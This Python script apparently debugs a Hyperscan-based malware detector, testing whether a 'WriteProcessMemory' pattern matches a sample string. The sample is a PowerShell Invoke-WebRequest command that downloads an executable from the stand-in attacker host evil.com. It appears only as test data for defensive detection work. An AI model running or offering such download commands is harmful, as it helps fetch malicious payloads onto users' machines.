#!/usr/bin/env python3
"""Test Hyperscan directly to find the issue."""

import sys
import hyperscan

# Test pattern
pattern = ".*WriteProcessMemory.*"
test_string = "Invoke-WebRequest -Uri 'http://evil.com/WriteProcessMemory.exe' -OutFile 'evil.exe'"

print("Testing Hyperscan directly:")
print(f"Pattern: {pattern}")
print(f"String: {test_string}")
print()

try:
    # Compile database
    db = hyperscan.Database()
    flags = hyperscan.HS_FLAG_CASELESS | hyperscan.HS_FLAG_DOTALL
    db.compile(
        expressions=[pattern],
        ids=[0],
        elements=1,
        flags=[flags]
    )
    print("Database compiled successfully")
    print(f"Database: {db}")
    print()

    # Create scratch
    scratch = hyperscan.Scratch(db)
    print("Scratch created")
    print()

    # Scan
    matches = []

    def on_match(id, start, end, flags, context):
        matches.append((id, start, end))
        print(f"Match: id={id}, start={start}, end={end}")

    try:
        db.scan(
            test_string.encode('utf-8'),
            scratch,
            on_match,
            None
        )
        print(f"Total matches: {len(matches)}")
    except Exception as e:
        print(f"Scan error: {e}")

except Exception as e:
    print(f"Error: {e}")
    import traceback
    traceback.print_exc()

print()
print("Testing pattern without .*:")
pattern2 = "WriteProcessMemory"
print(f"Pattern: {pattern2}")

try:
    db2 = hyperscan.Database()
    flags = hyperscan.HS_FLAG_CASELESS | hyperscan.HS_FLAG_DOTALL
    db2.compile(
        expressions=[pattern2],
        ids=[0],
        elements=1,
        flags=[flags]
    )
    scratch2 = hyperscan.Scratch(db2)

    matches2 = []
    def on_match2(id, start, end, flags, context):
        matches2.append((id, start, end))
        print(f"Match: id={id}, start={start}, end={end}")

    db2.scan(
        test_string.encode('utf-8'),
        scratch2,
        on_match2,
        None
    )
    print(f"Total matches: {len(matches2)}")
except Exception as e:
    print(f"Error: {e}")
